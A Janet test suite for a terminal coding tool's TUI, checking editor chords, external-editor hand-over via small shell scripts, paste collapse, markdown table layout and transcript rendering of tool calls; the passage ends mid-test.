# test-tui.janet -- the full-screen TUI: the editor, the keymap, paste
# collapse, markdown and transcript layout, the fold of gateway frames, the
# frame's geometry, slash routing, and an end-to-end prompt round trip
# through a pseudo-terminal against the mock provider.  Unit cases follow
# upstream test/tui (editor-test, keys, composer-test, markdown and layout
# expectations).
#
# SPDX-License-Identifier: MIT

(use /test/harness)
(import /nodecode/util)
(import /nodecode/json)
(import /nodecode/term/message :as msg)
(import /nodecode/tui/theme)
(import /nodecode/tui/editor)
(import /nodecode/tui/keys)
(import /nodecode/tui/history)
(import /nodecode/tui/composer)
(import /nodecode/tui/format)
(import /nodecode/tui/prompt-highlight :as hl)
(import /nodecode/tui/model :as m)
(import /nodecode/tui/frame)
(import /nodecode/tui/paint)
(import /nodecode/tui/mouse)
(import /nodecode/tui/select)
(import /nodecode/tui/view)
(import /nodecode/tui/paint)
(import /nodecode/tui/connection)
(import /nodecode/tui/toast)
(import /nodecode/tui/settings-sheet)
(import /nodecode/tui/local-command)
(import /nodecode/tui/external-editor)
(import /nodecode/tui/prompt-stash)
(import /nodecode/tui/exit-guard)
(import /nodecode/tui/questions)
(import /nodecode/tui/gateway :as gw)
(import /nodecode/mailbox)
(import /nodecode/tui/dialog)
(import /nodecode/config)
(import /nodecode/tui/transcript/markdown :as md)
(import /nodecode/tui/transcript/ingest :as ig)
(import /nodecode/tui/transcript/layout :as lay)
(import /nodecode/ui/panel)
(import /nodecode/ui/text :as uitext)
(import /nodecode/shell)
(import /test/mock)
(import /nodecode/image/fit)
(import /nodecode/tui/app)

(def home (scratch-home "tui"))
(theme/set-color-profile! :none)
(history/set-composer-history-path! nil)

(defn ed-make [value &named width]
  (def e (editor/make-editor :width (or width 40)))
  (editor/insert e value)
  (put e :row 0) (put e :col 0)
  e)
(defn ed-key [e code &opt md] (editor/handle-key e (msg/key code :mod (or md 0) :text (if (bytes? code) code ""))))
(defn cursor [e] [(e :row) (e :col)])

(deftest "editor inserts, splits lines and resets"
  (def e (editor/make-editor))
  (check (editor/empty-editor? e) "starts empty")
  (editor/insert e "ab")
  (check (deep= [0 2] (cursor e)) "insert advances the caret")
  (editor/insert e "\ncd")
  (check (= "ab\ncd" (editor/value e)) "a newline splits the line")
  (check (deep= [1 2] (cursor e)))
  (editor/reset e)
  (check (= "" (editor/value e)) "reset empties the buffer"))

(deftest "editor motion and word chords"
  (def e (ed-make "ab\ncd"))
  (put e :col 2)
  (ed-key e :right)
  (check (deep= [1 0] (cursor e)) "right wraps to the next line")
  (ed-key e :left)
  (check (deep= [0 2] (cursor e)) "left wraps back")
  (def w (ed-make "alpha beta"))
  (ed-key w "e" msg/mod-ctrl)
  (check (deep= [0 10] (cursor w)) "ctrl+e is the line end")
  (ed-key w "a" msg/mod-ctrl)
  (check (deep= [0 0] (cursor w)) "ctrl+a is the line start")
  (ed-key w :right msg/mod-ctrl)
  (check (deep= [0 5] (cursor w)) "ctrl+right walks to the word's end, as readline does")
  (ed-key w :right msg/mod-ctrl)
  (check (deep= [0 10] (cursor w)) "and again past the space to the next word's end")
  (ed-key w "e" msg/mod-ctrl)
  (ed-key w "w" msg/mod-ctrl)
  (check (= "alpha " (editor/value w)) "ctrl+w deletes the word before the caret")
  (def k (ed-make "alpha beta"))
  (put k :col 5)
  (ed-key k "k" msg/mod-ctrl)
  (check (= "alpha" (editor/value k)) "ctrl+k kills to the line end")
  (def t (ed-make "ab"))
  (put t :col 1)
  (ed-key t "t" msg/mod-ctrl)
  (check (= "ba" (editor/value t)) "ctrl+t transposes"))

(deftest "editor backspace, delete and newline chords"
  (def e (ed-make "ab\ncd"))
  (put e :row 1)
  (ed-key e :backspace)
  (check (= "abcd" (editor/value e)) "backspace at a line start merges the lines")
  (def d (ed-make "abc"))
  (ed-key d "d" msg/mod-ctrl)
  (check (= "bc" (editor/value d)) "ctrl+d deletes at the caret")
  (def n (ed-make "ab"))
  (put n :col 1)
  (ed-key n "j" msg/mod-ctrl)
  (check (= "a\nb" (editor/value n)) "ctrl+j splits the line")
  (def p (editor/make-editor))
  (check (not (ed-key p "x" msg/mod-ctrl)) "a ctrl chord the table does not name types nothing")
  (ed-key p "x")
  (check (= "x" (editor/value p)) "a plain character inserts"))

(deftest "editor wraps at its width, caps its height, and tracks the caret cell"
  (def e (ed-make "hello world again" :width 6))
  (check (deep= @["hello " "world " "again"] (editor/visible-lines e)) "wrapped at six columns")
  (put e :max-height 2)
  (check (= 2 (editor/height e)) "the height is capped")
  (def c (ed-make "abcdefghij" :width 5))
  (put c :col 7)
  (check (deep= [2 1] (editor/cursor-screen-position c)) "the caret cell is the painted cell")
  (def s (ed-make "and d"))
  (put s :col 5)
  (ed-key s :left msg/mod-shift)
  (ed-key s :left msg/mod-shift)
  (check (= " d" (editor/selected-text s)) "shift marks as it moves"))

(deftest "keymap: defaults, overrides, labels"
  (def km (keys/resolve-keybinds []))
  (check (keys/keybind-matches? km :quit "q" msg/mod-ctrl) "ctrl+q quits")
  (check (keys/keybind-matches? km :submit :enter 0) "enter submits")
  (check (keys/keybind-matches? km :toggle-viewport "o" msg/mod-ctrl) "ctrl+o toggles the viewport")
  (check (= "Shift+Enter / Alt+Enter / Ctrl+J" (keys/keybind-chords-label km :insert-newline)))
  (def over (keys/resolve-keybinds [[:quit "ctrl+x"] [:help "none"]]))
  (check (keys/keybind-matches? over :quit "x" msg/mod-ctrl) "an override replaces the chords")
  (check (not (keys/keybind-matches? over :quit "q" msg/mod-ctrl)))
  (check (empty? (over :help)) "none unbinds"))

(deftest "external editor: the Ctrl+G keybind and the editor it names"
  (def km (keys/resolve-keybinds []))
  (check (keys/keybind-matches? km :external-editor "g" msg/mod-ctrl) "ctrl+g opens the external editor")
  (check (= "Ctrl+G" (keys/keybind-chords-label km :external-editor)))
  (check (not (some (fn [[action]] (and (not= action :external-editor) (keys/keybind-matches? km action "g" msg/mod-ctrl)))
                    keys/keybind-actions))
         "no other action holds ctrl+g")
  (defn env [t] (fn [name] (t name)))
  (check (= "code -w" (external-editor/editor-command (env {"VISUAL" "code -w" "EDITOR" "nano"}))) "VISUAL first, its arguments kept")
  (check (= "nano" (external-editor/editor-command (env {"VISUAL" "" "EDITOR" "nano"}))) "an empty VISUAL falls through to EDITOR")
  (check (= "vi" (external-editor/editor-command (env {}) false)) "vi when neither is set")
  (check (= "notepad" (external-editor/editor-command (env {}) true)) "notepad on Windows when neither is set"))

(deftest "external editor: the draft goes out and comes back"
  (unless (not-on-windows "the editor scripts" "they are POSIX shell scripts")
    (def dir (util/path-join home "editor"))
    (util/mkdirp dir)
    (defn script [name body]
      (def p (util/path-join dir name))
      (spit p (string "#!/bin/sh\n" body "\n"))
      (os/chmod p 8r755)
      p)
    # Each script notes the path it was given, so the temp file's removal
    # can be seen.
    (def seen (util/path-join dir "seen"))
    (def rewrite (script "rewrite.sh" (string "printf %s \"$1\" > " seen "\nsed 's/old/new/' \"$1\" > \"$1.x\" && cat \"$1.x\" > \"$1\" && rm \"$1.x\"")))
    (def failing (script "failing.sh" "echo junk > \"$1\"\nexit 3"))
    (def args (script "args.sh" "printf 'got %s\\n' \"$1\" > \"$2\""))
    (def emptying (script "emptying.sh" ": > \"$1\""))
    (def was (os/getenv "VISUAL"))
    (defn ctrl-g
      "Ctrl+G on MODEL under VISUAL: the hand-over the key asks for, its
      thunk run here (no terminal to lend), and the message folded."
      [model visual]
      (os/setenv "VISUAL" visual)
      (def [_ cmd] (frame/handle-key model (msg/key "g" :mod msg/mod-ctrl)))
      (def lend (and cmd (cmd)))
      (when (msg/is? lend :hand-over)
        (frame/update model ((lend :thunk))))
      lend)
    (defer (os/setenv "VISUAL" was)
      (def model (m/make-model :session-id "s"))
      (editor/insert (model :editor) "fix the old bug")
      (check (msg/is? (ctrl-g model rewrite) :hand-over) "ctrl+g asks the loop to lend the terminal")
      (check (= "fix the new bug" (editor/value (model :editor))) "the saved file becomes the draft, its newline dropped")
      (def draft-file (string (slurp seen)))
      (check (and (string/has-suffix? ".md" draft-file) (not (os/stat draft-file))) "the .md temp file is removed")
      (check (nil? (composer/active-status model)) "a good edit says nothing")
      (ctrl-g model failing)
      (check (= "fix the new bug" (editor/value (model :editor))) "a nonzero exit keeps the draft")
      (check (string/find "exited 3" (get (composer/active-status model) :text "")) "and says so in the composer status")
      (check (get (composer/active-status model) :error-p) "as a failure")
      (composer/show-status model nil)
      (ctrl-g model "true")
      (check (= "fix the new bug" (editor/value (model :editor))) "an unchanged file keeps the draft")
      (check (nil? (composer/active-status model)) "quietly")
      (ctrl-g model emptying)
      (check (= "" (editor/value (model :editor))) "an emptied file clears the draft, as prime's does")
      (ctrl-g model (string args " -w"))
      (check (= "got -w" (editor/value (model :editor))) "the command's own arguments ride before the file")
      (ctrl-g model (util/path-join dir "no-such-editor"))
      (check (= "got -w" (editor/value (model :editor))) "an editor that is not there keeps the draft")
      (check (string/find "exited 127" (get (composer/active-status model) :text "")) "and says it exited")
      (dialog/open-picker-dialog model "Pick" [(dialog/picker-row :label "One" :value 1)] nil)
      (check (nil? (ctrl-g model rewrite)) "an open dialog owns ctrl+g: nothing is handed over")
      (check (= "got -w" (editor/value (model :editor)))))))

(deftest "composer: paste collapse and expansion"
  (def model (m/make-model :session-id "s"))
  (composer/attach-composer-paste model "short\r\npaste")
  (check (= "short\npaste" (editor/value (model :editor))) "a small paste lands verbatim, CRLF collapsed")
  (editor/reset (model :editor))
  (def big (string/join (seq [i :range [0 12]] (string "line " i)) "\n"))
  (composer/attach-composer-paste model big)
  (check (= "[Paste #1] " (editor/value (model :editor))) "past ten lines the paste collapses to a marker")
  (check (= (string "[Paste #1] holds 12 lines, " (length big) " characters · sent whole") (get-in model [:composer-status :text]))
         "and says what the marker holds")
  (check (first (composer/composer-status-lines model 80)) "under the draft, where it stands until the draft moves")
  (check (= (string "see " big " and [Paste #9]") (composer/expand-composer-pastes model "see [Paste #1] and [Paste #9]"))
         "the marker expands at submit; an unknown one passes through"))

(deftest "composer: a sent or cleared prompt goes into the history with its pastes, never a bare marker"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 80 24))
  (def big (string/join (seq [i :range [0 12]] (string "row " i)) "\n"))
  (composer/attach-composer-paste model big)
  (frame/update model (msg/key "c" :mod msg/mod-ctrl))
  (check (= big (string/trim (first (model :prompt-history)))) (string/format "%q" (first (model :prompt-history)))))

(deftest "header: a long title shows whole where there is room, cut with … only to the room left"
  (def title "Markdown formatting demo with heading, list, code, table")
  (def model (m/make-model :session-id "s"))
  (put model :session-title title)
  (ig/apply-event (model :state) {"type" "turn.input_committed"
                                  "payload" {"content" [{"type" "text" "text" "hi"}] "disposition" "started" "role" "user"}
                                  "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:00.000Z"}})
  (defn header [w]
    (frame/update model (msg/window-size w 30))
    (string/join (array/slice (map mouse/plain-frame-row (frame/compose-frame model)) 0 3) "\n"))
  (check (string/find title (header 140)) (header 140))
  (check (string/find title (header 100)) (header 100))
  (def narrow (header 40))
  (check (and (string/find "…" narrow) (not (string/find "..." narrow))) narrow)
  (check (= "日本語のセッ…" (util/one-line "日本語のセッション" :cap 7)) "a cap counts characters, never cuts one")
  # The header measures columns itself: a wide title never overruns its row.
  (def wide (string/repeat "日本語" 30))
  (set (model :session-title) wide)
  (check (all |(<= (uitext/display-width $) 60) (string/split "\n" (header 60))) (header 60))
  (check (string/find "…" (header 60)) "cut with its …"))

(deftest "header: a long title is cut at a word, not through one"
  (def model (m/make-model :session-id "s"))
  (put model :session-title "Markdown table, code block, and repeated long word")
  (ig/apply-event (model :state) {"type" "turn.input_committed"
                                  "payload" {"content" [{"type" "text" "text" "hi"}] "disposition" "started" "role" "user"}
                                  "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:00.000Z"}})
  (def title (model :session-title))
  (each w [40 44 50]
    (frame/update model (msg/window-size w 30))
    (def head (find |(string/find "Markdown" $) (map mouse/plain-frame-row (frame/compose-frame model))))
    (def cut (and head (string/find "…" head) (string/trimr (first (peg/match ~(* (any " ") (<- (to "…"))) head)))))
    (check (and cut (string/has-prefix? cut title) (= 32 (get title (length cut))))
           (string w ": " head))))

(deftest "markdown: headings, emphasis, lists, fences, tables"
  (def ls (md/markdown-llines "# Title\n\nSome **bold** and `code`.\n\n- one\n  - two\n\n```js\nlet x = 1;\n```\n\n| a | b |\n|---|---|\n| 1 | 2 |" :width 60))
  (def texts (map |($ :text) ls))
  (check (index-of "Title" texts) "the heading's words, its marker hidden")
  (check (find |(and (= :heading ($ :role))) ls) "a heading role")
  (check (find |(= "• one" ($ :text)) ls) "a bullet")
  (check (find |(= "  ◦ two" ($ :text)) ls) "a nested bullet")
  (check (find |(= :code ($ :role)) ls) "a fence's lines are code")
  (check (find |(string/find "1" ($ :text)) ls) "the table's cells"))

(deftest "markdown: a table shown as records holds a long header to a third of the width, and a URL in the value column"
  (def head "Alpha cells hold fifteen plain words so that the table stays easy to count here")
  (def cell "Delta cells hold fifteen plain words so that the table stays easy to count here too")
  (def url "https://example.com/resources/a-very-long-path-segment/and-another-one-final-version.html")
  # Nine columns of long cells cannot wrap in a grid at 100: records.
  (def more (string/repeat " | some longer words here" 7))
  (def ls (md/markdown-llines (string "| " head " | Beta" (string/repeat " | Gamma" 7) " |\n|---|---" (string/repeat "|---" 7) "|\n| " cell " | " url more " |") :width 100))
  (def texts (map |($ :text) ls))
  (def at (string/find "Delta" (find |(string/find "Delta" $) texts)))
  (check (<= at 40) (string/format "the values start within the first 40 columns: %d\n%s" at (string/join texts "\n")))
  (check (find |(string/has-suffix? "easy to count here too" $) texts) (string/join texts "\n"))
  (def tail (find |(string/find "version.html" $) texts))
  (check (and tail (= at (string/find (string/trim tail) tail))) (string "the URL's end stays in the value column: " tail))
  (check (find |(string/has-prefix? " Alpha" $) texts) "the long label wraps in its column")
  (check (all |(<= (uitext/display-width $) 100) texts) "no line past the width"))

(deftest "markdown: a table too wide for its widest cells wraps them in a grid, falling back to records only when a column would be narrower than 12"
  (def row (string/join (seq [c :range [0 5]] (string "cell " c " holds **six** plain words here")) " | "))
  (def src (string "| A | B | C | D | E |\n|---|---|---|---|---|\n" (string/join (seq [_ :range [0 6]] (string "| " row " |")) "\n")))
  (each w [200 100]
    (def ls (md/markdown-llines src :width w))
    (def texts (map |($ :text) (filter |(not ($ :rule)) ls)))
    (check (all |(string/find "│" $) texts) (string w ": a grid, not records\n" (string/join texts "\n")))
    (check (all |(<= (uitext/display-width $) w) texts) (string w ": no line past the width"))
    (check (< (length ls) 30) (string w ": far fewer rows than records: " (length ls)))
    (def bars (map |(seq [i :range [0 (length $)] :when (string/has-prefix? "│" (string/slice $ i))] i) texts))
    (check (all |(deep= (first bars) $) bars) (string w ": the columns line up\n" (string/join texts "\n")))
    (check (find |(= :inline-strong ($ :tone)) (mapcat |($ :spans) ls)) (string w ": a cell's bold kept where it wraps")))
  (def narrow (md/markdown-llines src :width 60))
  (check (string/has-prefix? " A  cell 0" ((first narrow) :text)) "at 60 the columns would be under 12: records"))

(deftest "markdown: a record's first value row is never cut short by the time: the time stands above the records"
  (def head "Alpha beta gamma delta epsilon zeta eta theta iota kappa lambda mu nu xi omicron")
  (def value "Morning sunlight spilled across quiet hills while farmers gathered tools and walked toward waiting fields together")
  (def more (string/repeat " | some longer words here" 7))
  (def src (string "| " head " | River mountain" (string/repeat " | Copper" 7) " |\n|---|---" (string/repeat "|---" 7) "|\n| " value " | Evening winds" more " |"))
  (def rows ((lay/llines-rows (lay/stamp-transcript-llines (md/markdown-llines src :width 100) "7:14 PM" 100) 100) 1))
  (check (= "7:14 PM" (string/trim (rows 0))) (string "the time on a row of its own:\n" (string/join rows "\n")))
  (def at (string/find "Morning" (rows 1)))
  (def value-rows (filter |(and (> (length $) at) (not (all |(= 32 $) (string/slice $ at))))
                          (take-while |(not (string/find "River" $)) (array/slice rows 1))))
  (check (= 2 (length value-rows)) (string/format "the value wraps once, no ragged third row:\n%s" (string/join rows "\n")))
  (check (all |(= at (- (length $) (length (string/triml (string/slice $ at))))) value-rows)
         (string/format "every value row in the value column (from %d):\n%s" at (string/join rows "\n"))))

(deftest "markdown: a number with nothing after it yet is the list's next item, not prose"
  (def ls (md/markdown-llines "9. Humble wombat\n10. Sunny canary\n11." :width 60))
  (def last-line (last ls))
  (check (and (indexed? (last-line :role)) (= :ordinal ((last-line :role) 0))) (string/format "an item while it streams: %q" (last-line :role)))
  (check (= ((ls 1) :role) (last-line :role)) "right-aligned as its neighbour of the same width")
  (check (= :list-mark ((first (last-line :spans)) :tone)) "its number in the list's tone"))

(defn fold-file [state path]
  (each line (string/split "\n" (slurp path))
    (def f (try (json/decode line) ([_] nil)))
    (when (dictionary? f)
      (def p (f "payload"))
      (case (p "type")
        "session_stream_event" (ig/apply-event state (get-in p ["frame" "event"]))
        "item_delta" (ig/apply-delta state (p "delta") (p "turn_id"))))))

(defn ev [type payload &opt turn]
  {"type" type "payload" payload
   "metadata" {"turn_id" (or turn "t1") "occurred_at" "2026-01-01T10:00:00.000Z"}})

(deftest "layout: a ($ name) string shows as a quoted preview, not as code run together"
  (defn cmd [form strings] (lay/tool-command-string (json/encode {"form" form "strings" strings})))
  (check (= `(sh "git status")` (cmd `(sh ($ "s"))` {"s" "git status"})) "a one-line string is quoted whole")
  (check (= `(write-file "calc.py" "def add(a, b):…" +3 lines)`
            (cmd `(write-file "calc.py" ($ "t"))` {"t" "def add(a, b):\n    return a\n\nprint(1)\n"}))
         "a file is its first line and how many more")
  (check (= `(sh "say \"hi\" \\ there")` (cmd `(sh ($ "s"))` {"s" `say "hi" \ there`})) "quotes and backslashes are escaped")
  (check (= `(sh ($ "missing"))` (cmd `(sh ($ "missing"))` {})) "an unknown name stays as written"))

(deftest "ingest and layout: a cancelled turn keeps what it streamed, dimmed and marked stopped"
  (def st (ig/make-state))
  (ig/apply-event st (ev "turn.input_committed" {"content" [{"type" "text" "text" "hi"}] "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.started" {"model" "m1" "provider" "mock"}))
  (ig/apply-delta st {"type" "reasoning" "text" "pondering"} "t1")
  (ig/apply-delta st {"type" "text" "text" "# Decorators\n\nA decorator wraps"} "t1")
  (ig/apply-event st (ev "turn.cancelled" {}))
  (def answer (find ig/assistant-text? (ig/transcript-rows st)))
  (check (and answer (= "# Decorators\n\nA decorator wraps" (answer :text))) "the streamed answer survives the cancel")
  (check (and answer (answer :voided) (not (bytes? (answer :voided)))) "sealed and dimmed, no label of its own")
  (put lay/scope :detail :standard)
  (put lay/scope :expanded nil)
  (def [_ plains] (lay/transcript-line-table (lay/project-state st :width 60)))
  (check (find |(string/find "A decorator wraps" $) plains) "Standard still shows it")
  (check (not (find |(= "Stopped." (string/trim $)) plains)) "no Stopped. line over the footer's")
  (check (find |(string/find "Stopped after" $) plains) "and the cancelled footer")
  (def st3 (ig/make-state))
  (ig/apply-event st3 (ev "turn.started" {"model" "m1" "provider" "mock"}))
  (ig/apply-delta st3 {"type" "text" "text" "Half an"} "t1")
  (ig/apply-event st3 (ev "turn.assistant_message_completed" {"blocks" [{"type" "text" "text" "Half an"}] "interrupted" true}))
  (ig/apply-event st3 (ev "turn.cancelled" {}))
  (def kept (find ig/assistant-text? (ig/transcript-rows st3)))
  (check (and kept (kept :voided)) "the gateway's kept answer reads as stopped, live and on a replay")
  (check (= 1 (count ig/assistant-text? (ig/transcript-rows st3))) "once")
  (def st2 (ig/make-state))
  (ig/apply-event st2 (ev "turn.started" {"model" "m1" "provider" "mock"}))
  (ig/apply-delta st2 {"type" "text" "text" "half"} "t1")
  (ig/apply-event st2 (ev "turn.completed" {"rounds" 1}))
  (check (not (find ig/assistant-text? (ig/transcript-rows st2))) "a completed turn still drops text no fact confirmed"))

(deftest "ingest and layout: a call a cancelled turn never answered reads stopped"
  (def st (ig/make-state))
  (ig/apply-event st (ev "turn.input_committed" {"content" [{"type" "text" "text" "hi"}] "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.started" {"model" "m1" "provider" "mock"}))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"form\":\"(sh [\\\"sleep\\\" \\\"8\\\"])\"}"}))
  (ig/apply-event st {"type" "turn.cancelled" "payload" {"retracted" false}
                      "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:03.000Z"}})
  (def call (find |(= :tool-call ($ :kind)) (ig/transcript-rows st)))
  (check (= "stopped" (call :tool-status)) "the call reads stopped")
  (check (call :ended-ms) "its clock stopped at the turn's end")
  (put lay/scope :detail :standard)
  (put lay/scope :expanded nil)
  (def [_ plains] (lay/transcript-line-table (lay/project-state st :width 60)))
  # The argv reads as the command it runs, as (sh "sleep 8") would.
  (check (find |(and (string/find "Waiting 8s" $) (string/find "stopped" $)) plains) (string/join plains "\n"))
  (check (not (find |(string/find "Running" $) plains)) "nothing says it still runs"))

(deftest "layout: a call still running says what it does in the present"
  (def st (ig/make-state))
  (ig/apply-event st (ev "turn.started" {"model" "m1" "provider" "mock"}))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"form\":\"(ev/sleep 8)\"}"}))
  (def call (find |(= :tool-call ($ :kind)) (ig/transcript-rows st)))
  (check (= "Waiting 8s" (lay/tool-summary-words call)) "running: Waiting 8s")
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "content" "nil" "is-error" false}))
  (def done (find |(= :tool-call ($ :kind)) (ig/transcript-rows st)))
  (check (= "Waited 8s" (lay/tool-summary-words done)) "done: Waited 8s")
  (check (= "Edited 2 files"
            (lay/tool-summary-words @{:kind :tool-call :tool-name "eval" :tool-status "complete"
                                      :metadata {"workspace_diff" {"files" [{"path" "a"} {"path" "b"}]}}}))
         "several files edited say the verb"))

(deftest "layout: a run of one call whose words are its title draws the call line alone"
  (def st (ig/make-state))
  (ig/apply-event st (ev "turn.started" {"model" "m1" "provider" "mock"}))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"form\":\"(ev/sleep 8)\"}"}))
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "content" "nil" "is-error" false}))
  (put lay/scope :detail :standard)
  (put lay/scope :expanded nil)
  (def [_ plains] (lay/transcript-line-table (lay/project-state st :width 80)))
  (def said (filter |(string/find "Waited 8s" $) plains))
  (check (= 1 (length said)) (string "said once: " (string/join plains "\n")))
  (check (string/find "✓" (first said)) "the call line, its mark"))

(deftest "ingest and layout: a turn folds into rows and projects"
  (def st (ig/make-state))
  (ig/apply-event st (ev "turn.input_committed" {"content" [{"type" "text" "text" "hi"}] "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.started" {"model" "m1" "provider" "mock"}))
  (ig/apply-delta st {"type" "text" "text" "Hello **wor"} "t1")
  (ig/apply-delta st {"type" "text" "text" "ld**"} "t1")
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"form\":\"(+ 1 2)\"}"}))
  (ig/apply-event st {"type" "turn.tool_result" "payload" {"call-id" "c1" "tool-name" "eval" "result" "3"}
                      "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:01.200Z"}})
  (ig/apply-event st (ev "turn.assistant_message_completed" {"message" {"content" "Hello **world**"}}))
  (ig/apply-event st (ev "turn.completed" {"rounds" 1}))
  (def rows (ig/transcript-rows st))
  (check (find |(and (= :text ($ :kind)) (= "user" ($ :role)) (= "hi" (string ($ :text)))) rows) "the prompt row")
  (check (find |(and (= :tool-call ($ :kind)) (= "eval" ($ :tool-name))) rows) "the tool row")
  (check (find |(and (ig/assistant-text? $) (= "Hello **world**" (string ($ :text)))) rows) "the answer row")
  (put lay/scope :detail :standard)
  (put lay/scope :expanded nil)
  (def [_ plains] (lay/transcript-line-table (lay/project-state st :width 60)))
  (check (find |(string/find "Ran 1 command" $) plains) "Standard folds the call into a run")
  (check (find |(= "✓ (+ 1 2) · ↑ 1 ↓ 1 line · 1.2s" (string/trim $)) plains)
         "and lists its call the prime way, done, its lines in and out, its time")
  (check (find |(string/find "Hello world" $) plains) "the answer's markdown is rendered")
  (check (not (find |(string/find "completed" $) plains)) "the terminal divider is hidden")
  (def st2 (ig/make-state))
  (ig/apply-event st2 (ev "turn.input_committed" {"content" [{"type" "text" "text" "hi"}] "disposition" "started" "role" "user"}))
  (ig/apply-event st2 (ev "turn.started" {"model" "m1" "provider" "mock"}))
  (ig/apply-event st2 (ev "turn.tool_call_started" {"call-id" "c2" "tool-name" "eval" "arguments" "{\"form\":\"(spit p x)\"}"}))
  (ig/apply-event st2 (ev "turn.tool_result" {"call-id" "c2" "tool-name" "eval" "result" `""`}))
  (ig/apply-event st2 (ev "turn.completed" {"rounds" 1}))
  (def [_ plains2] (lay/transcript-line-table (lay/project-state st2 :width 60)))
  (def call-line (find |(string/find "✓" $) plains2))
  (check (and call-line (not (string/find "↓" call-line))) (string "an empty answer is no output line: " call-line))
  (check (find |(= "Worked for 0.0s · 1 tool call" (string/trim $)) plains) "the turn's worked footer stands in for it")
  (check (= "Worked for 24.8s · 2 tool calls · 40k tokens · 90.0% cached"
            (ig/turn-worked-text @{:outcome "completed" :elapsed-ms 24800 :tools 2
                                   :usage {:input 3600 :cached 32400 :output 4000}}))
         "elapse, calls, tokens and the cache's share")
  (let [lines ((lay/row-display-block @{:kind :finish-divider :text ""
                                        :worked @{:outcome "completed" :elapsed-ms 4500 :tools 1
                                                  :usage {:input 6 :cached 2500 :output 100}}} :width 52) :lines)
        texts (filter |(not (empty? $)) (map |(string/trim (lay/plain-frame-row $)) lines))]
    (check (= 1 (length texts)) (string "narrow: the worked line stays one row: " (string/format "%q" texts)))
    (check (string/has-prefix? "Worked for 4.5s · 1 tool call" (first texts)) "its time and calls kept")
    (check (not (string/has-suffix? "·" (first texts))) "whole parts dropped"))
  (check (= "Stopped after 1m 05s" (ig/turn-worked-text @{:outcome "cancelled" :elapsed-ms 65000}))
         "a cancelled turn says so; no calls, no count")
  (check (= "Worked for 2.0s · 1 tool call" (ig/turn-worked-text @{:outcome "completed" :elapsed-ms 2000 :tools 1})))
  (check (= "Worked · 1 tool call · ~12 tokens"
            (ig/turn-worked-text @{:outcome "completed" :tools 1 :usage {:input 10 :output 2 :estimated true}}))
         "no clock, an estimate marked")
  (put lay/scope :detail :developer)
  (def [_ dev] (lay/transcript-line-table (lay/project-state st :width 60)))
  (check (find |(string/find "(+ 1 2)" $) dev) "Developer shows the call's form")
  (check (find |(string/find "⎿ 3" $) dev) "and its output behind the gutter")
  (check (find |(string/has-suffix? "(+ 1 2) · 1.2s" (string/trimr $)) dev) "its card's header ends on its time")
  (put lay/scope :detail :standard))

(defn diff-meta [& files]
  {"workspace_diff" {"files" (seq [[path a r] :in files] {"path" path "added" a "removed" r})}})

(deftest "layout: a listed call's changed files ride under it, three then +N files"
  (def st (ig/make-state))
  (ig/apply-event st (ev "turn.input_committed" {"content" "edit" "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.started" {}))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"form\":\"(spit)\"}"}))
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "result" "ok"
                                              "metadata" (diff-meta ["src/a.janet" 3 1] ["src/b.janet" 0 2]
                                                                    ["src/c.janet" 1 0] ["src/d.janet" 4 4])}))
  (ig/apply-event st (ev "turn.completed" {}))
  (put lay/scope :detail :standard)
  (put lay/scope :expanded nil)
  (def [_ plains] (lay/transcript-line-table (lay/project-state st :width 60)))
  (def at (find-index |(string/find "✓ Edited 4 files" $) plains))
  (check at (string "the call is listed, its words naming it: " (string/join plains "\n")))
  (check (deep= @["▸ src/a.janet +3 -1" "▸ src/b.janet +0 -2" "▸ src/c.janet +1 -0" "+1 file"]
                (map string/trim (array/slice plains (inc at) (+ at 5))))
         (string/format "%j" (array/slice plains (inc at) (+ at 5))))
  (def [line] (lay/diff-file-llines (find |(= :tool-call ($ :kind)) (ig/transcript-rows st))))
  (check (deep= @[:diff-added :danger] (map |($ :tone) (line :spans))) "added green, removed in the danger tone")
  (check (= "+3" (string/slice (line :text) ((first (line :spans)) :start) ((first (line :spans)) :end))) "the span is the added count")
  (def none (ig/make-row {:kind :tool-call :tool-name "eval" :metadata {"workspace_diff" {"files" [] "truncated" 2}}}))
  (check (deep= @["    +2 more files not listed"] (map |($ :text) (lay/diff-file-llines none))) "the diff's truncated files, a row of their own")
  (def both (ig/make-row {:kind :tool-call :tool-name "eval"
                          :metadata {"workspace_diff" {"files" (seq [i :range [0 5]] {"path" (string i) "added" 1 "removed" 0}) "truncated" 1}}}))
  (check (deep= @["    +2 files" "    +1 more file not listed"] (map |($ :text) (array/slice (lay/diff-file-llines both) 3)))
         "the listed ones past three, then the unlisted"))

(deftest "layout: the changes ledger folds the session's calls, newest first, once each"
  (def st (ig/make-state))
  (defn call [turn id meta]
    (ig/apply-event st (ev "turn.input_committed" {"content" "go" "disposition" "started" "role" "user"} turn))
    (ig/apply-event st (ev "turn.tool_call_started" {"call-id" id "tool-name" "eval" "arguments" "{}"} turn))
    (ig/apply-event st (ev "turn.tool_result" {"call-id" id "tool-name" "eval" "result" "ok" "metadata" meta} turn)))
  (call "t1" "c1" (diff-meta ["a.txt" 3 1] ["b.txt" 2 0]))
  (call "t2" "c2" (diff-meta ["a.txt" 1 1]))
  (def entries (lay/changes-ledger st))
  (check (deep= @["a.txt" "b.txt"] (map |($ :path) entries)) "the newest change first")
  (def a (first entries))
